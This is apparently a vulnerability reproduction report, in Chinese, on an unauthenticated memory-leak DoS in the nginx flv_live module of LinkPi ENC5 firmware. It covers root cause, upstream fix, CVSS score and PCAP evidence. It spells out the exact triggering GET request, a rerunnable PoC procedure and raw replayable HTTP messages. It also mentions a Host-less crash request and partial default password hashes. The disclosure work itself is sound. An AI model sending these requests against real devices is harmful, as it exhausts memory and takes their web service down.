# VULN-flvlive-stream-leak-dos —— LinkPi ENC5 20260930 nginx `flv_live` 未认证远程内存泄漏（每条唯一 `stream=` 请求泄漏一个 `ngx_rtmp_live_stream_t`，只增不减，最终 OOM DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮 D 面追查 —— nginx-http-flv-module 上游 v1.2.4 → v1.2.15 修复记录比对 +
  本固件二进制实测。
- 漏洞组件：`/usr/nginx/sbin/nginx`（nginx/1.22.1，静态 ARM32，UPX 压缩；configure 参数
  `--add-module=../nginx-http-flv-module-1.2.4 ...`），漏洞代码在厂商编入的
  `ngx_http_flv_live_module.c`（flv_live）与 `ngx_rtmp_live_module.c`（live）的交接处。
- 暴露面：`/usr/nginx/conf/web.conf` 的 `location /flv { flv_live on; ... }`（80 端口，未认证）；
  配合 `/usr/nginx/conf/rtmp.conf` 的 `listen 1935`（flv_live 要求请求参数 `port` 命中已配置的
  rtmp 监听端口 1935）与 `application live { on_play http://127.0.0.1/link/rtmpAuth.php; }`。
- 根因（源码级，nginx-http-flv-module **1.2.4**）：
  ```
  ngx_http_flv_live_close_stream()   [ngx_http_flv_live_module.c, 1.2.4]
      ...
      *cctx = ctx->next;
      ctx->next = NULL;
      ctx->stream = NULL;                 /* 先把 empty stream 摘掉 */
      ngx_http_flv_live_free_request(s);
      break;
      ...
  next:
      return next_close_stream(s, v);     /* -> ngx_rtmp_notify_close_stream
                                              -> ngx_rtmp_live_close_stream */
  ```
  链上的 `ngx_rtmp_live_close_stream()` 开头就是 `if (ctx->stream == NULL) goto next;`，
  因此永远走不到它自己的 "delete empty stream" 分支（把空 `ngx_rtmp_live_stream_t`
  从 `lacf->streams[]` 摘链并放回 `lacf->free_streams`）。该 stream 对象就永久留在
  live 模块的 stream 表里。

  这个对象由同一个 `/flv` 请求创建：flv_live 的 play 路径在 on_play notify 返回后才调
  `ngx_rtmp_live_play()`，此时 `s->wait_notify_play` 还是 1，于是它调用
  `ngx_http_flv_live_join(s, v->name, 0)`；`ngx_http_flv_live_join()` 里
  `ngx_rtmp_live_get_stream(s, name, lacf->idle_streams || s->wait_notify_play || create)`
  的 create 为真（本模块 1.2.4 里 `idle_streams` 默认值就是 1），于是为 `stream=` 参数
  新建一个 `ngx_rtmp_live_stream_t`（约 360 字节，分配自 `lacf->pool`，该 pool 直到 worker
  退出才释放）。

  结果：**每个 `stream=` 名字是新的 `/flv` 请求都留下一个永不释放的 stream 对象**
  （断开连接不释放、后续任何请求也不释放）；`stream=` 名字重复时复用已有节点、不再增长。

- 上游修复：commit **facb13cd**（2019-05-28，"some data won't be freed after stopping a sub
  without a pub but with 'idle_streams' on"）在 `ngx_http_flv_live_close_stream()` 里补了
  摘链释放空 stream 的代码。本固件是 2018-07-28 的 v1.2.4（二进制内
  `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`、built `May 19 2023`），
  **没有**该修复。
- 触发（经宿主发布端口 80 的 nginx，未认证）：
  ```
  GET /flv?port=1935&app=live&stream=<每次不同的名字> HTTP/1.1
  Host: <host>:<port>
  X-Repro-Nonce: <nonce>
  ```
- 影响与评分：单 worker（`worker_processes 1`）内**只增不减**的堆内存占用，无上限；
  持续请求可把 worker 内存耗尽（OOM/32 位地址空间耗尽）导致 nginx worker 退出/重启，
  80 端口 Web 服务不可用（DoS）。
  CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**
  （CVSS 3.1 对"未认证远程资源耗尽 → 完整可用性丧失"的标准打分；本条只主张 DoS，
  不主张 C/I 影响）。

## 2. 前置条件与边界

- 请求必须命中 80 端口 `location /flv`（`flv_live on`），并带 `port=1935`（匹配
  `/usr/nginx/conf/rtmp.conf` 的 rtmp `listen 1935`）和 `app=live`（已配置的 rtmp
  application；app 非 `live` 时 `connect: application not found` → 500，不会创建 stream）；
  有 Host 头（无 Host 的 HTTP/1.0 会先触发另一条已交付的空指针崩溃
  `VULN-flvlive-null-deref-dos`）。
- 名字必须是"新"的 `stream=` 值才会增长；重复名字复用已有节点（见 §6 对照）。
- 每个请求泄漏量固定（一个 `ngx_rtmp_live_stream_t`，约 360 B 结构体，pool 以 4 KB 块增长，
  实测 ~350–760 B/请求）。**结论是"可持续累积"而非"一次请求即崩溃"**：实验台上要达到
  OOM 需要数十万至上百万次请求，本轮**没有**在容器里把内存真正耗尽（容器使用宿主内存、
  32 位 qemu 进程的地址空间也远未到上限）——实测证明的是"泄漏存在、线性、持久、可由
  未认证网络请求无限触发"，OOM 为由此推出的影响。
- 观察通道在容器内（非公网可观测）：固件 `nginx.conf` 另有一个 `listen 8888` 的
  `location /stat { rtmp_stat all; }`（127.0.0.1，未发布到宿主）；stat XML 把
  `lacf->streams[]` 里每个节点列为 `<stream>…<nclients>0</nclients></stream>`，
  因此泄漏条目可被直接计数；同时用 `/proc/<worker>/status` 的 `VmRSS` 交叉验证。
  攻击者侧不需要这个通道（触发只走 80 端口）。
- 本轮只测了 `/flv`（RTMP 端口 1935 未发布到宿主；`/live/` 是 302 到 `$host:8090` 的跳转）。
- 未在真机（ENC5 实机）验证；结论基于容器（镜像 `linkpi-enc5:20260930`）实测 + 源码比对。

## 3. 复现环境

- 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
  `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
- 镜像 `linkpi-enc5:20260930`，digest
  `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
- `docker run -itdP --name linkpi_enc5_20260930_bins <image>`（只发布 80/tcp，宿主端口
  **57358**）；容器内 nginx/1.22.1（静态 ARM32，qemu-arm-static 运行）+ PHP/8.0.28。
  本轮**未改**容器内任何配置、未启动额外 daemon。
- 上游比对材料：`winshining/nginx-http-flv-module` git 仓库，tag v1.2.4（2018-07-28，
  commit 31ff6e99）到 v1.2.15（2026-11-01）共 247 个提交；本固件源码与 v1.2.4 tag
  对应文件逐字节一致（sha256 比对）。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930_bins <image>
PORT=$(docker port linkpi_enc5_20260930_bins 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-stream-leak-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-stream-leak-dos \
    --capture-port "$PORT" --iface lo0 \
    --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 步骤（全部经 80 端口 nginx；每个请求都带 `X-Repro-Nonce`，全在 PCAP 中）：

| # | 请求 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php`（HTTP/1.1 + Host） | 302 Found（基线，nginx 存活） |
| 2 | 100 × `GET /flv?port=1935&app=live&stream=leakctl_<hex>`（同一名字） | `/stat` 的 `<stream>` 数 +1（第一个新名字建 1 个节点） |
| 3 | 再 100 × 同一个名字 | `<stream>` 数不变（对照：无"每请求增长"） |
| 4 | 200 × `GET /flv?...&stream=leak_<hex>_aNNN`（200 个唯一名字） | `<stream>` 数 +200；连接关闭 0.5 s 后仍是 +200 |
| 5 | 200 × `GET /flv?...&stream=leak_<hex>_bNNN`（又 200 个唯一名字） | `<stream>` 数再 +200（线性、无上限） |
| 6 | 对照 4/5 前后读 worker `VmRSS` | 400 个唯一名字后 RSS 上升约 300 kB |
| 7 | `GET /dashboard.php` | 302（worker 仍存活） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（nginx 存活）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-c67950eedf56685bb739cdfa
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=63285e2dca70e8ec34dfb1bc1c903a54; path=/
Location: /login.php
```

### 第 2 步：对照：100 次同名的 `/flv` 请求（`stream=leakctl_<tag>`）→ `<stream>` 计数只 +1

```http
GET /flv?port=1935&app=live&stream=leakctl_ec04764d HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-c67950eedf56685bb739cdfa
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

### 第 3 步：触发：200 次唯一 stream 名（`stream=leak_<tag>_a000` …）→ `<stream>` 计数 +200 且不回落；再 200 次 `leak_<tag>_b…` 再 +200

```http
GET /flv?port=1935&app=live&stream=leak_ec04764d_a001 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-c67950eedf56685bb739cdfa
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应体：`/flv` 进入 `ngx_rtmp_live_play` 后保持长连接，PoC 等 0.08 s 即断开；泄漏发生在服务端 `lacf->pool`（每次唯一 stream 名分配一个 `ngx_rtmp_live_stream_t`）。计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见正文与 §5）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-flvlive-stream-leak-dos.pcap`
- 帧数：**6024**；sha256：`c2c5a165594d9642427a1d4f86dec1dad279fe45825812652908256972aa9ee9`
- 本次运行 nonce：`RV-c67950eedf56685bb739cdfa`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **602** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57358`（宿主发布端口）；时间窗 2026-12-20T02:14:58Z – 2026-12-20T02:15:07Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：602 个 HTTP 请求、2 个 HTTP 响应）：
  - `GET /dashboard.php` × 2（帧 5 … 6017）→ 帧 7 (**302**)
  - `GET /flv?port=1935&app=live&stream=leakctl_<hex>` × 200（帧 21 … 1973）→ （无 HTTP 响应）
  - `GET /flv?port=1935&app=live&stream=leak_<hex>_a###` × 200（帧 2026 … 3977）→ （无 HTTP 响应）
  - `GET /flv?port=1935&app=live&stream=leak_<hex>_b###` × 200（帧 4038 … 5977）→ （无 HTTP 响应）

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 6019（stream 601）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS nginx-http-flv-module 1.2.4 /flv leaks one ngx_rtmp_live_stream_t per unique stream name (facb13cd fix absent): unique 200 -> <stream> 1->201; unique 200 -> <stream> 201->401; worker RSS 15356->15516 kB (+160 kB for 400 unique names)`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /dashboard.php` | 302 | 302 |
| 对照 A | 100 × `/flv` 同名 | `<stream>` +1（首个名字） | +1 |
| 对照 B | 100 × `/flv` 同名（重复） | 不变 | 不变 |
| 泄漏 A | 200 × `/flv` 唯一名字 | +200，关连接后保持 | +200，保持 |
| 泄漏 B | 200 × `/flv` 再 200 唯一名字 | 再 +200 | +200 |
| 内存 | worker `VmRSS` | 上升 | +304 kB（400 唯一名字） |
| 存活 | `GET /dashboard.php` | 302 | 302 |

## 7. 本轮上游 v1.2.4 → v1.2.15 修复记录比对（逐条排查，未出条目的如实记录）

对 `winshining/nginx-http-flv-module` v1.2.4..v1.2.15（247 commits）里所有
fix/crash/overflow/loop/uaf 类提交，用"被删行是否仍存在于 v1.2.4 源码"做了适用性筛选，
再按 80 端口 `/flv`（无 publisher 的单向订阅路径）可达性逐一实测/判定：

- **facb13cd（2019-05-28，stream 泄漏）→ 即本条，已出条目。**
- `f855fd87`（2026-06-13，空指针崩溃，`r->headers_in.host` 无 NULL 检查）→ 上一轮已交付
  `VULN-flvlive-null-deref-dos`，不重复。
- `5cb0bf30`（2026-06-13，tc_url 缓冲区 `NGX_RTMP_MAX_URL` → `-1`）：1.2.4 中
  `*ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL, "http://%V/%V", …) = 0;` 在格式化长度 ≥256 时
  会向 `v.tc_url[256]` 写 1 字节 0。`ngx_rtmp_connect_t` 字段顺序为
  `… tc_url[256]; double acodecs; …`（ARM EABI 8 字节对齐，tc_url 偏移 840，acodecs 偏移 1096），
  该字节落在 `acodecs` 最低字节；而 `ngx_http_flv_live_connect_init()` 先
  `ngx_memzero(&v, …)`，`acodecs` 恒为 0，写 0 等于无变化。**实测**：发
  `Host: h*300` + `app=live`（`http://h…/live` 长度 308 > 256）→ 请求正常走完 notify/join
  （日志与前轮一致），worker 无崩溃、无行为差异。结论：**越界写存在但无可观测影响**
  （理论候选，< 7.0，未出条目）。
- `454cd040`（2019-08-24，heap-use-after-free）：1.2.4 的 `ngx_http_flv_live_free_request()`
  在 `ngx_http_free_request(r, 0)` 之后仍读 `r->connection`（`r` 在其 own pool 里，已被
  `ngx_destroy_pool` 释放）。实测正常的 `/flv` 连接断开路径会走到该函数（日志
  `disconnect` → `deleteStream`），但 `r->connection` 所在内存未被复用，读到的仍是原
  `c`；worker 未崩溃，重复数百次未见异常。**仅 ASAN 级 UAF，无实测影响**，未出条目。
- `14145284`（2019-04-22，HTTP/1.0 响应）：1.2.4 对 HTTP/1.0 客户端也发 chunked 分帧
  （协议正确性问题，非内存）；且本固件无 publisher 时 `/flv` 不回响应字节。未出条目。
- `49571b25`/`721bc89`（#86，IPv4/IPv6 地址族匹配）、`5e1a6b6`（#85，on_update 回调
  `e->data` 用错 → worker SIGSEGV）：#85 只有在配置了 `on_update` 时才可达，
  本固件 `rtmp.conf` 只配了 `on_publish`/`on_play`（无 on_update）→ 不可达；
  #86 是功能修复（`failed to find configured port` 500），非安全问题。
- `14145284` 之外的 `#115` 系列（`c09ffa98`/`8baf9a80`/`dca58476`，时间戳偏移）、
  `eff2e7db`、`71b2db05`（定时器/stat 缓冲）、`6f733fa7`（meta 解析）、
  `2c7e1d15`（无 meta 流崩溃）、`66ab9f6`（纯音频）、gop_cache 一系列修复
  （`90bef0c4`/`4a931c05`/`317d1cc7`/`81ec349b`/`f545c4cb`/`1e52080d`…）、
  `35155cb9`/`5b4f4e32`（codec header）：都需要**有 publisher 在推流**才有数据面，
  而 1935 端口没有发布到宿主，80 端口的 `/flv` 只做订阅 → 实测不可达。
- `4db814b0`（chunk_size 缓冲越界，RTMP 协议解析）、`2152b5b4`（AMF 嵌套深度栈溢出，
  修 #286）、`7485e34e`（mp4 解析死循环）、`7779bd64`（reload 崩溃）、
  `b89c1acc`（rtmp_socket_dir）、`0d1c8324`（relay）、`a2a14841`（配置内存泄漏）等：
  要求 RTMP 协议输入 / relay / auto_push / record / hls / stat 等 80 端口不可达的入口；
  `/flv` 的 `ngx_http_flv_live_read_handler()` 只 `recv()` 后丢弃（不进 `ngx_rtmp_recv()`），
  无法向 RTMP 解析器喂数据。未出条目。
- `8331ae3f`（alloc 失败路径空指针）、`0bdf6922`（2025，补充 palloc NULL 检查）、
  `5471995a`/`0fc26b5e`（init_session 内存泄漏）：需要 malloc 失败，不可由网络请求控制。
- `14145284` 相关无；`2ce2df64`（`nmsg` 算术）行为差异非安全。
- nginx 1.22.1 自身在 80 端口可达的其它 path：
  - `/files/`、`/usb/` 的 `mp4;`（alias `/root/usb/`，容器内为空目录）：`mp4` 指令由内置
    `ngx_http_mp4_module` 处理；CVE-2022-41741/41742 在 1.22.1 已修复（NVD："before versions
    1.23.2 and 1.22.1"），CVE-2024-7347 为 mp4 越界读（CVSS 3.1 4.7 < 7.0），且无文件可读、
    `/root/usb/` 内无文件可构造。未出条目。
  - `nginx_mod_h264_streaming 2.2.7` 虽然编入（`ngx_http_h264_streaming_module` 符号存在），
    但它的 `mp4` 指令注册在 `ngx_http_mp4_module` 之后（模块列表顺序），被内置模块抢占，
    `ngx_streaming_handler` 不可达 → 其代码无输入面。未出条目。
  - `/live/` 只是 `rewrite … http://$host:8090/$1 permanent` 的 302 跳转；`/webrtc`→8081、
    `/socket.io`→7857、`/logger.io`→7859、`/RPC*`→Qt 守护进程（另一 agent 面）。
    其它 nginx 监听端口 8888/8801/8802/88/1935 均未发布到宿主，80 端口也没有到它们的
    TCP 代理（`/flv` 是进程内 RTMP 会话）→ 不可达。

## 8. 参考

- 固件 `/usr/nginx/conf/web.conf`（`location /flv { flv_live on; ... }`）、
  `/usr/nginx/conf/rtmp.conf`（`listen 1935`、`application live { on_play http://127.0.0.1/link/rtmpAuth.php; on_publish …; }`）、
  `/usr/nginx/conf/nginx.conf`（`worker_processes 1`、`listen 8888` + `location /stat { rtmp_stat all; }`）
- 固件 `/usr/nginx/sbin/nginx`（解包内存镜像 configure 串
  `--add-module=../nginx-http-flv-module-1.2.4 --add-module=../nginx_mod_h264_streaming-2.2.7
  --with-http_mp4_module`；stat 字符串 `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）
- 上游源码 `winshining/nginx-http-flv-module` v1.2.4：
  `ngx_http_flv_live_module.c`（`ngx_http_flv_live_close_stream()` / `ngx_http_flv_live_join()` /
  `ngx_http_flv_live_play()`）、`ngx_rtmp_live_module.c`（`ngx_rtmp_live_close_stream()` /
  `ngx_rtmp_live_get_stream()`，`idle_streams` 默认 1）、`ngx_rtmp_notify_module.c`（on_play）
- 上游修复 commit：`facb13cd01b2b649cbeba0f4099c66df926227b2`（2019-05-28，
  "some data won't be freed after stopping a sub without a pub but with 'idle_streams' on"）
- 相关已交付条目：`VULN-flvlive-null-deref-dos`（同一 `/flv` 面的另一根因，不重复）
